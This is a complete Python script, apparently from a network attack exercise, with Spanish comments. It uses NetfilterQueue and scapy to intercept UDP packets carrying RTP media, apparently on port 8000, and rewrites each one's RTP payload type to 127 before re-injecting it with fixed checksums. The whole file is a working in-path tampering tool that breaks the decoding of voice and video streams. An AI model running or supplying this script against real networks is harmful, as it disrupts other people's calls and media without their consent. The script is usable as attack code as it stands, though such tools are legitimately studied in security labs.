from netfilterqueue import NetfilterQueue
from scapy.all import IP, UDP, Raw

contador = 0

def procesar(pkt):
    global contador
    scapy_pkt = IP(pkt.get_payload())
    if scapy_pkt.haslayer(UDP) and scapy_pkt.haslayer(Raw):
        raw_bytes = bytearray(scapy_pkt[Raw].load)
        # Cabecera RTP mínima = 12 bytes y versión RTP = 2 (primeros 2 bits)
        if len(raw_bytes) >= 12 and (raw_bytes[0] >> 6) == 2:
            pt_original = raw_bytes[1] & 0x7F
            raw_bytes[1] = (raw_bytes[1] & 0x80) | 127
            scapy_pkt[Raw].load = bytes(raw_bytes)

            del scapy_pkt[IP].len
            del scapy_pkt[IP].chksum
            del scapy_pkt[UDP].len
            del scapy_pkt[UDP].chksum
            pkt.set_payload(bytes(scapy_pkt))

            contador += 1
            if contador <= 15 or contador % 100 == 0:
                print(f"[!] Paquete #{contador}: RTP Payload Type {pt_original} -> 127")
    pkt.accept()

nfq = NetfilterQueue()
nfq.bind(1, procesar)
print("Alterando Payload Type RTP en UDP 8000... (Ctrl+C para salir)")
try:
    nfq.run()
except KeyboardInterrupt:
    nfq.unbind()
